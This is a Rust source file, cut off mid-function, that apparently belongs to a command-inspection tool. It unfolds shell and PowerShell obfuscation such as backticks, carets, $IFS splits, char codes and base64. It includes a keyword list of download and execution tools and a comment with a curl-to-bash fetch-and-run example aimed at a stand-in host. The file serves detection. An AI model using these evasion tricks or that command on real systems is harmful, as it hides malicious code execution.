use std::collections::HashMap;

use crate::base64::decode_text_base64;
use crate::types::{InspectConfig, ObfuscationKind};
use crate::unicode::truncate_utf8;

const MAX_VARIABLES: usize = 64;

#[derive(Debug, Clone)]
pub(crate) struct DeobfuscationResult {
    pub text: String,
    pub decoded_payloads: Vec<String>,
    pub signals: Vec<ObfuscationKind>,
    pub rounds: usize,
    pub saw_ps_encoded_command: bool,
    /// True when unfolding hit `max_expanded_bytes`, so the tail may have been cut off.
    pub clamped: bool,
}

fn push_unique<T: PartialEq>(vec: &mut Vec<T>, val: T) {
    if !vec.contains(&val) {
        vec.push(val);
    }
}

pub(crate) fn deobfuscate(input: &str, cfg: &InspectConfig) -> DeobfuscationResult {
    let mut text = input.to_string();
    let mut signals = Vec::new();
    let mut decoded_payloads = Vec::new();
    let mut rounds = 0;
    let mut saw_ps_encoded_command = false;
    let mut clamped = false;

    for _ in 0..cfg.max_rounds {
        let before = text.clone();
        rounds += 1;

        // Pass A: Escape stripping (PowerShell backticks, cmd carets, POSIX quote/backslash splitting)
        text = pass_strip_escapes(&text, &mut signals, cfg.max_expanded_bytes);

        // Pass B: ANSI-C quotes, printf hex/octal, PowerShell [char] / [char[]]
        text = pass_decode_char_escapes(&text, &mut signals, cfg.max_expanded_bytes);

        // Pass C: PowerShell -f format operator
        text = pass_format_operator(&text, &mut signals, cfg.max_expanded_bytes);

        // Pass D: String operations (reversal, .Replace, -join, concatenation)
        text = pass_string_ops(&text, &mut signals, cfg.max_expanded_bytes);

        // Pass E: Variable propagation & cmd %VAR:~start,len% slicing
        text = pass_variables_and_env(&text, &mut signals, cfg.max_expanded_bytes);

        // Pass F: Base64 & PowerShell -EncodedCommand decoding
        let (next, enc_seen) = pass_base64(
            &text,
            &mut signals,
            &mut decoded_payloads,
            cfg.max_decoded_b64_bytes,
            cfg.max_expanded_bytes,
        );
        if enc_seen {
            saw_ps_encoded_command = true;
        }
        text = next;

        if text.len() > cfg.max_expanded_bytes {
            text = truncate_utf8(&text, cfg.max_expanded_bytes).0.to_string();
        }
        // Passes clamp internally at a UTF-8 boundary, which drops at most 3 further bytes.
        clamped |= text.len() + 3 >= cfg.max_expanded_bytes;

        if text == before {
            break;
        }
    }

    DeobfuscationResult {
        text,
        decoded_payloads,
        signals,
        rounds,
        saw_ps_encoded_command,
        clamped,
    }
}

// ============================================================================
// Pass A: Escape Stripping
// ============================================================================

const POSIX_OBFUSCATED_KEYWORDS: &[&str] = &[
    "curl",
    "wget",
    "bash",
    "sh",
    "zsh",
    "dash",
    "ksh",
    "eval",
    "exec",
    "python",
    "python3",
    "perl",
    "ruby",
    "node",
    "base64",
    "http",
    "https",
    "iex",
    "irm",
    "iwr",
    "powershell",
    "pwsh",
    "mshta",
    "certutil",
    "bitsadmin",
    "regsvr32",
    "cmd",
];

fn pass_strip_escapes(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    let s0 = strip_posix_backslash_newlines(input, signals);
    let s1 = strip_ps_backticks(&s0, signals);
    let s2 = strip_cmd_carets(&s1, signals);
    let s3 = strip_posix_empty_quotes(&s2, signals);
    let s4 = strip_posix_backslashes(&s3, signals);
    let s5 = strip_posix_waf_splits(&s4, signals);
    if s5.len() > max_len {
        truncate_utf8(&s5, max_len).0.to_string()
    } else {
        s5
    }
}

/// Joins mid-word POSIX backslash-newline splits (`cu\\\nrl` -> `curl`, `s\\\nh` -> `sh`) when
/// the joined token forms a shell/download keyword, leaving Windows paths (`C:\dir\`) untouched.
fn strip_posix_backslash_newlines(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains("\\\n") && !input.contains("\\\r\n") {
        return input.to_string();
    }
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut out = String::with_capacity(n);
    let mut i = 0;
    let mut joined_any = false;
    while i < n {
        if bytes[i] == b'\\' {
            let nl_len = if i + 1 < n && bytes[i + 1] == b'\n' {
                Some(2)
            } else if i + 2 < n && bytes[i + 1] == b'\r' && bytes[i + 2] == b'\n' {
                Some(3)
            } else {
                None
            };
            if let Some(skip) = nl_len {
                let after_nl = i + skip;
                if i > 0
                    && after_nl < n
                    && bytes[i - 1].is_ascii_alphabetic()
                    && bytes[after_nl].is_ascii_alphabetic()
                {
                    let mut left = i;
                    while left > 0 && bytes[left - 1].is_ascii_alphabetic() {
                        left -= 1;
                    }
                    // Don't touch Windows paths like `C:\foo\`
                    let preceded_by_path_sep =
                        left > 0 && matches!(bytes[left - 1], b'\\' | b':');
                    if !preceded_by_path_sep {
                        let mut right = after_nl;
                        while right < n && bytes[right].is_ascii_alphabetic() {
                            right += 1;
                        }
                        let mut candidate = String::with_capacity((i - left) + (right - after_nl));
                        candidate.push_str(&input[left..i]);
                        candidate.push_str(&input[after_nl..right]);
                        let low = candidate.to_ascii_lowercase();
                        if POSIX_OBFUSCATED_KEYWORDS.contains(&low.as_str()) {
                            joined_any = true;
                            i = after_nl;
                            continue;
                        }
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    if joined_any {
        push_unique(signals, ObfuscationKind::QuoteOrBackslashSplit);
    }
    out
}

/// Unfolds classic POSIX WAF bypass splits in linear time:
/// - `$IFS` / `${IFS}` (with optional trailing `$9`) -> space
/// - empty command substitution (`c$()url`, ``c``url``) -> stripped
/// - empty/positional variable splitting inside words (`c$@url`, `c$*url`, `c$9url`, `c${x}u${y}rl`)
/// - single-level Bash brace command expansion (`{curl,-s,http://...}`, `{bash,}`)
fn strip_posix_waf_splits(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains('$') && !input.contains("``") && !input.contains('{') {
        return input.to_string();
    }

    let mut text = input.to_string();
    let mut changed = false;

    // 1. `$IFS` / `${IFS}` -> space (plus optional glued `$9` / `$1`)
    if text.contains("$IFS") || text.contains("${IFS}") {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let mut i = 0;
        while i < bytes.len() {
            if text[i..].starts_with("${IFS}") {
                out.push(' ');
                i += 6;
                changed = true;
                if i + 1 < bytes.len() && bytes[i] == b'$' && bytes[i + 1].is_ascii_digit() {
                    i += 2;
                }
                continue;
            }
            if text[i..].starts_with("$IFS")
                && (i + 4 >= bytes.len() || !(bytes[i + 4].is_ascii_alphanumeric() || bytes[i + 4] == b'_'))
            {
                out.push(' ');
                i += 4;
                changed = true;
                if i + 1 < bytes.len() && bytes[i] == b'$' && bytes[i + 1].is_ascii_digit() {
                    i += 2;
                }
                continue;
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        text = out;
    }

    // 2. Empty command substitutions `$()` and `` `` `` adjacent to word characters (preserving ``` fences)
    if text.contains("$()") || text.contains("``") {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let mut i = 0;
        while i < bytes.len() {
            if text[i..].starts_with("$()") {
                let prev_alnum = i > 0 && bytes[i - 1].is_ascii_alphanumeric();
                let next_alnum = i + 3 < bytes.len() && bytes[i + 3].is_ascii_alphanumeric();
                if prev_alnum || next_alnum {
                    changed = true;
                    i += 3;
                    continue;
                }
            }
            if text[i..].starts_with("``")
                && !(i > 0 && bytes[i - 1] == b'`')
                && !(i + 2 < bytes.len() && bytes[i + 2] == b'`')
            {
                let prev_alnum = i > 0 && bytes[i - 1].is_ascii_alphanumeric();
                let next_alnum = i + 2 < bytes.len() && bytes[i + 2].is_ascii_alphanumeric();
                if prev_alnum || next_alnum {
                    changed = true;
                    i += 2;
                    continue;
                }
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        text = out;
    }

    // 3. Empty/positional variable splitting inside alphabetic words (`c$@url`, `c$*url`, `c$9url`, `c${x}u${y}rl`)
    if text.contains('$') {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i].is_ascii_alphabetic() {
                let start = i;
                let mut stripped = String::new();
                let mut had_split_var = false;
                let mut j = i;
                while j < bytes.len() {
                    if bytes[j].is_ascii_alphabetic() {
                        stripped.push(bytes[j] as char);
                        j += 1;
                    } else if bytes[j] == b'$' {
                        if j + 1 < bytes.len()
                            && (matches!(bytes[j + 1], b'@' | b'*') || bytes[j + 1].is_ascii_digit())
                        {
                            had_split_var = true;
                            j += 2;
                        } else if j + 2 < bytes.len() && bytes[j + 1] == b'{' {
                            if let Some(rel_end) = text[j + 2..].find('}') {
                                let name = &text[j + 2..j + 2 + rel_end];
                                if !name.is_empty()
                                    && name.len() <= 24
                                    && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
                                {
                                    had_split_var = true;
                                    j = j + 2 + rel_end + 1;
                                    continue;
                                }
                            }
                            break;
                        } else {
                            break;
                        }
                    } else {
                        break;
                    }
                }
                if had_split_var
                    && POSIX_OBFUSCATED_KEYWORDS.contains(&stripped.to_ascii_lowercase().as_str())
                {
                    out.push_str(&stripped);
                    changed = true;
                    i = j;
                    continue;
                }
                out.push_str(&text[start..j]);
                i = j;
                continue;
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        text = out;
    }

    // 4. Bash brace command expansion: `{curl,-s,http://drop.example/p.sh}|{bash,}`
    if text.contains('{') && text.contains(',') {
        let mut out = String::with_capacity(text.len());
        let bytes = text.as_bytes();
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] == b'{' && !(i > 0 && bytes[i - 1] == b'$') {
                if let Some(rel_close) = text[i + 1..].find('}') {
                    let inner = &text[i + 1..i + 1 + rel_close];
                    if inner.contains(',')
                        && !inner.contains('{')
                        && !inner.contains(char::is_whitespace)
                    {
                        let parts: Vec<&str> = inner.split(',').collect();
                        let first_low = parts[0].to_ascii_lowercase();
                        if POSIX_OBFUSCATED_KEYWORDS.contains(&first_low.as_str()) {
                            let expanded: Vec<&str> =
                                parts.into_iter().filter(|p| !p.is_empty()).collect();
                            out.push_str(&expanded.join(" "));
                            changed = true;
                            i = i + 1 + rel_close + 1;
                            continue;
                        }
                    }
                }
            }
            let ch = text[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
        }
        text = out;
    }

    if changed {
        push_unique(signals, ObfuscationKind::QuoteOrBackslashSplit);
    }
    text
}

fn is_ps_real_dq_escape(ch: char) -> bool {
    matches!(
        ch,
        '0' | 'a' | 'b' | 'e' | 'f' | 'n' | 'r' | 't' | 'u' | 'v' | '"' | '\'' | '`' | '$'
    )
}

fn strip_ps_backticks(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains('`') {
        return input.to_string();
    }
    let chars: Vec<char> = input.chars().collect();
    let n = chars.len();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;
    let mut stripped_any = false;

    while i < n {
        let ch = chars[i];

        // Preserve Markdown triple backticks untouched
        if !in_single && !in_double && ch == '`' && i + 2 < n && chars[i + 1] == '`' && chars[i + 2] == '`' {
            out.push_str("```");
            i += 3;
            continue;
        }

        if ch == '\'' && !in_double {
            in_single = !in_single;
            out.push(ch);
            i += 1;
            continue;
        }

        if ch == '"' && !in_single {
            in_double = !in_double;
            out.push(ch);
            i += 1;
            continue;
        }

        if ch == '`' && !in_single && i + 1 < n {
            let next = chars[i + 1];
            let prev = if i > 0 { Some(chars[i - 1]) } else { None };

            if in_double {
                // Inside double quotes, backtick before non-escape ASCII graphic is a no-op evasion
                if next.is_ascii_alphanumeric() && !is_ps_real_dq_escape(next) {
                    stripped_any = true;
                    i += 1;
                    continue;
                }
            } else {
                // Outside quotes: backtick inside a word token (e.g., i`e`x, I`nvoke-`Expression, h`t`t`p)
                let prev_word = prev.is_some_and(|p| p.is_ascii_alphanumeric() || matches!(p, '-' | '_' | '/' | ':' | '.'));
                let next_word = next.is_ascii_alphanumeric() || matches!(next, '-' | '_' | '/' | ':' | '.');
                if prev_word && next_word {
                    stripped_any = true;
                    i += 1;
                    continue;
                }
                // Leading backtick on a token that has another internal backtick (e.g., `i`e`x)
                if !prev_word && next.is_ascii_alphabetic() {
                    let mut j = i + 2;
                    let mut has_internal_bt = false;
                    while j < n && (chars[j].is_ascii_alphanumeric() || chars[j] == '`' || chars[j] == '-') {
                        if chars[j] == '`' && j + 1 < n && chars[j + 1].is_ascii_alphanumeric() {
                            has_internal_bt = true;
                            break;
                        }
                        j += 1;
                    }
                    if has_internal_bt {
                        stripped_any = true;
                        i += 1;
                        continue;
                    }
                }
            }
        }

        out.push(ch);
        i += 1;
    }

    if stripped_any {
        push_unique(signals, ObfuscationKind::BacktickEscape);
    }
    out
}

fn strip_cmd_carets(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains('^') {
        return input.to_string();
    }
    let chars: Vec<char> = input.chars().collect();
    let n = chars.len();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let mut stripped_any = false;

    while i < n {
        if chars[i] == '^' && i > 0 && i + 1 < n {
            let prev = chars[i - 1];
            let next = chars[i + 1];
            // Avoid regex `[^a-z]`, git `HEAD^2`, or spaces `a ^ b`
            let prev_ok = prev.is_ascii_alphanumeric() || matches!(prev, ':' | '/' | '.' | '-');
            let next_ok = next.is_ascii_alphabetic() || matches!(next, ':' | '/' | '.' | '-');
            let looks_like_git_ref = prev == 'D' && next.is_ascii_digit();
            if prev_ok && next_ok && !looks_like_git_ref {
                stripped_any = true;
                i += 1;
                continue;
            }
        }
        out.push(chars[i]);
        i += 1;
    }

    if stripped_any {
        push_unique(signals, ObfuscationKind::CaretEscape);
    }
    out
}

fn strip_posix_empty_quotes(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains("\"\"") && !input.contains("''") {
        return input.to_string();
    }
    let chars: Vec<char> = input.chars().collect();
    let n = chars.len();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let mut stripped_any = false;

    while i < n {
        if i + 1 < n && ((chars[i] == '"' && chars[i + 1] == '"') || (chars[i] == '\'' && chars[i + 1] == '\'')) {
            let prev_alnum = i > 0 && chars[i - 1].is_ascii_alphanumeric();
            let next_alnum = i + 2 < n && chars[i + 2].is_ascii_alphanumeric();
            if prev_alnum || next_alnum {
                stripped_any = true;
                i += 2;
                continue;
            }
        }
        out.push(chars[i]);
        i += 1;
    }

    if stripped_any {
        push_unique(signals, ObfuscationKind::QuoteOrBackslashSplit);
    }
    out
}

fn strip_posix_backslashes(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    if !input.contains('\\') {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let mut stripped_any = false;
    let mut in_single = false;
    let mut in_double = false;
    let mut chars = input.char_indices().peekable();

    while let Some(&(start, ch)) = chars.peek() {
        if ch == '\'' && !in_double {
            in_single = !in_single;
            out.push(ch);
            chars.next();
            continue;
        }
        if ch == '"' && !in_single {
            in_double = !in_double;
            out.push(ch);
            chars.next();
            continue;
        }
        if in_single || in_double || !(ch.is_ascii_alphanumeric() || ch == '\\' || ch == ':' || ch == '.') {
            out.push(ch);
            chars.next();
            continue;
        }

        // Collect a contiguous token
        let mut end = start;
        while let Some(&(idx, c)) = chars.peek() {
            if c.is_ascii_alphanumeric() || matches!(c, '\\' | ':' | '.' | '-' | '_') {
                end = idx + c.len_utf8();
                chars.next();
            } else {
                break;
            }
        }
        let token = &input[start..end];
        if !token.contains('\\') {
            out.push_str(token);
            continue;
        }
        // Ignore Windows drive paths (`C:\...`) and UNC paths (`\\server\...`)
        let bytes = token.as_bytes();
        if (bytes.len() >= 3 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' && bytes[2] == b'\\')
            || token.starts_with("\\\\")
        {
            out.push_str(token);
            continue;
        }

        let cleaned: String = token.chars().filter(|&c| c != '\\').collect();
        let lower = cleaned.to_ascii_lowercase();
        let bs_count = token.bytes().filter(|&b| b == b'\\').count();
        let is_known_kw = POSIX_OBFUSCATED_KEYWORDS.contains(&lower.as_str());
        // A single leading backslash (`\curl`, `\wget`) is standard POSIX alias-bypass syntax
        // (e.g. official RVM installer), not obfuscation. Strip it cleanly without flagging.
        if bs_count == 1 && token.starts_with('\\') && is_known_kw {
            out.push_str(&cleaned);
            continue;
        }
        // Check for dense single-char escaping like `c\u\r\l` or `\s\h`
        let is_dense_escape = bs_count >= 2 && cleaned.len() <= bs_count * 2 + 2 && cleaned.chars().all(|c| c.is_ascii_alphanumeric());

        if is_known_kw || is_dense_escape {
            stripped_any = true;
            out.push_str(&cleaned);
        } else {
            out.push_str(token);
        }
    }

    if stripped_any {
        push_unique(signals, ObfuscationKind::QuoteOrBackslashSplit);
    }
    out
}

// ============================================================================
// Pass B: ANSI-C Quoting, printf hex/octal, PowerShell [char] / [char[]]
// ============================================================================

fn pass_decode_char_escapes(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    let s1 = decode_ansi_c_quotes(input, signals);
    let s2 = decode_printf_escapes(&s1, signals);
    let s3 = decode_ps_char_arrays(&s2, signals);
    let s4 = decode_ps_single_chars(&s3, signals);
    if s4.len() > max_len {
        truncate_utf8(&s4, max_len).0.to_string()
    } else {
        s4
    }
}

fn decode_c_escapes(inner: &str) -> (String, bool) {
    let bytes = inner.as_bytes();
    let n = bytes.len();
    let mut out = String::with_capacity(inner.len());
    let mut i = 0;
    let mut decoded_hex_or_oct = false;

    while i < n {
        if bytes[i] == b'\\' && i + 1 < n {
            match bytes[i + 1] {
                b'x' | b'X' if i + 3 < n => {
                    if let (Some(h1), Some(h2)) = (hex_val(bytes[i + 2]), hex_val(bytes[i + 3])) {
                        let byte = (h1 << 4) | h2;
                        if (0x20..=0x7E).contains(&byte) || matches!(byte, b'\n' | b'\r' | b'\t') {
                            out.push(byte as char);
                            decoded_hex_or_oct = true;
                            i += 4;
                            continue;
                        }
                    }
                }
                b'u' if i + 5 < n => {
                    if let (Some(h1), Some(h2), Some(h3), Some(h4)) = (
                        hex_val(bytes[i + 2]),
                        hex_val(bytes[i + 3]),
                        hex_val(bytes[i + 4]),
                        hex_val(bytes[i + 5]),
                    ) {
                        let cp = ((h1 as u32) << 12) | ((h2 as u32) << 8) | ((h3 as u32) << 4) | (h4 as u32);
                        if let Some(ch) = char::from_u32(cp) {
                            out.push(ch);
                            decoded_hex_or_oct = true;
                            i += 6;
                            continue;
                        }
                    }
                }
                b'0'..=b'7' => {
                    let mut val: u32 = 0;
                    let mut j = i + 1;
                    let mut digits = 0;
                    while j < n && digits < 3 && (b'0'..=b'7').contains(&bytes[j]) {
                        val = (val << 3) | (bytes[j] - b'0') as u32;
                        j += 1;
                        digits += 1;
                    }
                    if digits >= 2 && (0x20..=0x7E).contains(&val) {
                        out.push(val as u8 as char);
                        decoded_hex_or_oct = true;
                        i = j;
                        continue;
                    }
                }
                b'n' => {
                    out.push('\n');
                    i += 2;
                    continue;
                }
                b'r' => {
                    out.push('\r');
                    i += 2;
                    continue;
                }
                b't' => {
                    out.push('\t');
                    i += 2;
                    continue;
                }
                b'\'' => {
                    out.push('\'');
                    i += 2;
                    continue;
                }
                b'\\' => {
                    out.push('\\');
                    i += 2;
                    continue;
                }
                _ => {}
            }
        }
        // Advance safely by one UTF-8 char
        let ch = inner[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    (out, decoded_hex_or_oct)
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn decode_ansi_c_quotes(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let mut found = false;

    while i < n {
        if bytes[i] == b'$' && i + 1 < n && bytes[i + 1] == b'\'' {
            // Find closing unescaped single quote
            let mut j = i + 2;
            while j < n {
                if bytes[j] == b'\\' && j + 1 < n {
                    j += 2;
                    continue;
                }
                if bytes[j] == b'\'' {
                    break;
                }
                j += 1;
            }
            if j < n && bytes[j] == b'\'' {
                let inner = &input[i + 2..j];
                let (decoded, decoded_hex) = decode_c_escapes(inner);
                if decoded_hex || decoded != inner {
                    found = true;
                    // Emit bare if simple command word, otherwise quoted
                    if !decoded.is_empty()
                        && decoded
                            .chars()
                            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '/' | ':'))
                    {
                        out.push_str(&decoded);
                    } else {
                        out.push('\'');
                        out.push_str(&decoded);
                        out.push('\'');
                    }
                    i = j + 1;
                    continue;
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::AnsiCQuote);
    }
    out
}

fn starts_with_ignore_ascii_case(s: &str, prefix_ascii: &str) -> bool {
    let sb = s.as_bytes();
    let pb = prefix_ascii.as_bytes();
    sb.len() >= pb.len() && sb[..pb.len()].eq_ignore_ascii_case(pb)
}

fn floor_char_boundary(s: &str, mut idx: usize) -> usize {
    idx = idx.min(s.len());
    while idx > 0 && !s.is_char_boundary(idx) {
        idx -= 1;
    }
    idx
}

fn decode_printf_escapes(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("printf") || !input.contains('\\') {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut found = false;

    while i < n {
        if starts_with_ignore_ascii_case(&input[i..], "printf") {
            let before_ok = i == 0 || !bytes[i - 1].is_ascii_alphanumeric();
            let after_ok = i + 6 < n && bytes[i + 6].is_ascii_whitespace();
            if before_ok && after_ok {
                let mut k = i + 6;
                while k < n && bytes[k].is_ascii_whitespace() {
                    k += 1;
                }
                if k < n && (bytes[k] == b'\'' || bytes[k] == b'"') {
                    let quote = bytes[k];
                    if let Some((inner, end_idx)) = read_quoted_literal(input, k) {
                        let (decoded, decoded_hex) = decode_c_escapes(&inner);
                        if decoded_hex {
                            found = true;
                            out.push_str(&input[i..k]);
                            out.push(quote as char);
                            out.push_str(&decoded);
                            out.push(quote as char);
                            i = end_idx;
                            continue;
                        }
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::AnsiCQuote);
    }
    out
}

fn parse_char_code(s: &str) -> Option<char> {
    let t = s.trim();
    let num = if let Some(hex) = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")) {
        u32::from_str_radix(hex, 16).ok()?
    } else {
        t.parse::<u32>().ok()?
    };
    if (0x20..=0x7E).contains(&num) || matches!(num, 0x09 | 0x0A | 0x0D) {
        Some(num as u8 as char)
    } else {
        None
    }
}

fn decode_ps_char_arrays(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("[char[]]") && !lower.contains("[system.char[]]") {
        return input.to_string();
    }

    let parens = ParenIndex::build(input);
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let n = input.len();
    let mut found = false;

    while i < n {
        let prefix_len = if starts_with_ignore_ascii_case(&input[i..], "[char[]]") {
            Some(8)
        } else if starts_with_ignore_ascii_case(&input[i..], "[system.char[]]") {
            Some(15)
        } else {
            None
        };

        if let Some(plen) = prefix_len {
            let mut k = i + plen;
            let bytes = input.as_bytes();
            while k < n && bytes[k].is_ascii_whitespace() {
                k += 1;
            }
            if k < n && bytes[k] == b'@' {
                k += 1;
            }
            if k < n && bytes[k] == b'(' {
                if let Some(close) = parens.close_of(k) {
                    let inner = &input[k + 1..close];
                    let parts: Vec<&str> = inner.split(',').collect();
                    if !parts.is_empty() && parts.len() <= 512 {
                        let mut decoded = String::with_capacity(parts.len());
                        let mut all_ok = true;
                        for part in parts {
                            if let Some(c) = parse_char_code(part) {
                                decoded.push(c);
                            } else {
                                all_ok = false;
                                break;
                            }
                        }
                        if all_ok {
                            found = true;
                            out.push('"');
                            out.push_str(&escape_dq(&decoded));
                            out.push('"');
                            i = close + 1;
                            continue;
                        }
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::CharCodeJoin);
    }
    out
}

fn decode_ps_single_chars(input: &str, signals: &mut Vec<ObfuscationKind>) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("[char]") && !lower.contains("[system.char]") {
        return input.to_string();
    }

    let parens = ParenIndex::build(input);
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    let n = input.len();
    let bytes = input.as_bytes();
    let mut found = false;

    while i < n {
        let prefix_len = if starts_with_ignore_ascii_case(&input[i..], "[char]") {
            Some(6)
        } else if starts_with_ignore_ascii_case(&input[i..], "[system.char]") {
            Some(13)
        } else {
            None
        };

        if let Some(plen) = prefix_len {
            let mut k = i + plen;
            while k < n && bytes[k].is_ascii_whitespace() {
                k += 1;
            }
            let (num_slice, end_idx) = if k < n && bytes[k] == b'(' {
                if let Some(close) = parens.close_of(k) {
                    (&input[k + 1..close], close + 1)
                } else {
                    ("", k)
                }
            } else {
                let start_num = k;
                if k + 2 <= n && bytes[k] == b'0' && matches!(bytes[k + 1], b'x' | b'X') {
                    k += 2;
                    while k < n && bytes[k].is_ascii_hexdigit() {
                        k += 1;
                    }
                } else {
                    while k < n && bytes[k].is_ascii_digit() {
                        k += 1;
                    }
                }
                (&input[start_num..k], k)
            };

            if !num_slice.is_empty() {
                if let Some(ch) = parse_char_code(num_slice) {
                    found = true;
                    out.push('"');
                    if ch == '"' {
                        out.push_str("`\"");
                    } else {
                        out.push(ch);
                    }
                    out.push('"');
                    i = end_idx;
                    continue;
                }
            }
        }

        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::CharCodeJoin);
    }
    out
}

// ============================================================================
// Pass C: PowerShell `-f` Format Operator
// ============================================================================

fn pass_format_operator(
    input: &str,
    signals: &mut Vec<ObfuscationKind>,
    max_len: usize,
) -> String {
    let lower = input.to_ascii_lowercase();
    if !lower.contains("-f") {
        return input.to_string();
    }

    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let n = bytes.len();
    let mut i = 0;
    let mut found = false;

    while i < n {
        // Match a quoted format string (optionally parenthesized) followed by `-f`
        if bytes[i] == b'"' || bytes[i] == b'\'' {
            if let Some((fmt_str, after_fmt)) = read_quoted_literal(input, i) {
                let mut k = after_fmt;
                while k < n && bytes[k].is_ascii_whitespace() {
                    k += 1;
                }
                // Check for exact `-f` operator (not `-fsSL` or `-force`)
                if k + 2 <= n
                    && bytes[k] == b'-'
                    && bytes[k + 1].eq_ignore_ascii_case(&b'f')
                    && (k + 2 == n || !bytes[k + 2].is_ascii_alphanumeric())
                {
                    let mut arg_pos = k + 2;
                    let mut args = Vec::new();
                    let mut parse_ok = true;

                    loop {
                        while arg_pos < n && bytes[arg_pos].is_ascii_whitespace() {
                            arg_pos += 1;
                        }
                        if arg_pos >= n {
                            parse_ok = false;
                            break;
                        }
                        // Allow parenthesized single literal like ("ys")
                        let mut unwrap_paren = false;
                        if bytes[arg_pos] == b'(' {
                            arg_pos += 1;
                            while arg_pos < n && bytes[arg_pos].is_ascii_whitespace() {
                                arg_pos += 1;
                            }
                            unwrap_paren = true;
                        }
                        if arg_pos < n && (bytes[arg_pos] == b'"' || bytes[arg_pos] == b'\'') {
                            if let Some((val, next_p)) = read_quoted_literal(input, arg_pos) {
                                args.push(val);
                                arg_pos = next_p;
                            } else {
                                parse_ok = false;
                                break;
                            }
                        } else if arg_pos < n && bytes[arg_pos].is_ascii_digit() {
                            let start_d = arg_pos;
                            while arg_pos < n && bytes[arg_pos].is_ascii_digit() {
                                arg_pos += 1;
                            }
                            args.push(input[start_d..arg_pos].to_string());
                        } else {
                            parse_ok = false;
                            break;
                        }

                        if unwrap_paren {
                            while arg_pos < n && bytes[arg_pos].is_ascii_whitespace() {
                                arg_pos += 1;
                            }
                            if arg_pos < n && bytes[arg_pos] == b')' {
                                arg_pos += 1;
                            } else {
                                parse_ok = false;
                                break;
                            }
                        }

                        let save = arg_pos;
                        while arg_pos < n && bytes[arg_pos].is_ascii_whitespace() {
                            arg_pos += 1;
                        }
                        if arg_pos < n && bytes[arg_pos] == b',' {
                            arg_pos += 1;
                            if args.len() >= 32 {
                                break;
                            }
                        } else {
                            arg_pos = save;
                            break;
                        }
                    }

                    if parse_ok && !args.is_empty() && fmt_str.contains('{') {
                        if let Some(formatted) = apply_ps_format(&fmt_str, &args, max_len) {
                            found = true;
                            out.push('"');
                            out.push_str(&escape_dq(&formatted));
                            out.push('"');
                            i = arg_pos;
                            continue;
                        }
                    }
                }
            }
        }
        let ch = input[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }

    if found {
        push_unique(signals, ObfuscationKind::FormatOperator);
    }
    if out.len() > max_len {
        truncate_utf8(&out, max_len).0.to_string()
    } else {
        out
    }
}

fn apply_ps_format(fmt_str: &str, args: &[String], max_len: usize) -> Option<String> {
    let mut out = String::with_capacity(fmt_str.len() + 32);
    let chars: Vec<char> = fmt_str.chars().collect();
    let n = chars.len();
    let mut i = 0;
    let mut replaced_any = false;

    while i < n {
        if chars[i] == '{' {
            if i + 1 < n && chars[i + 1] == '{' {
                out.push('{');
                i += 2;
                continue;
            }
            let mut j = i + 1;
            let mut idx_str = String::new();
            while j < n && chars[j].is_ascii_digit() {
                idx_str.push(chars[j]);
                j += 1;
            }
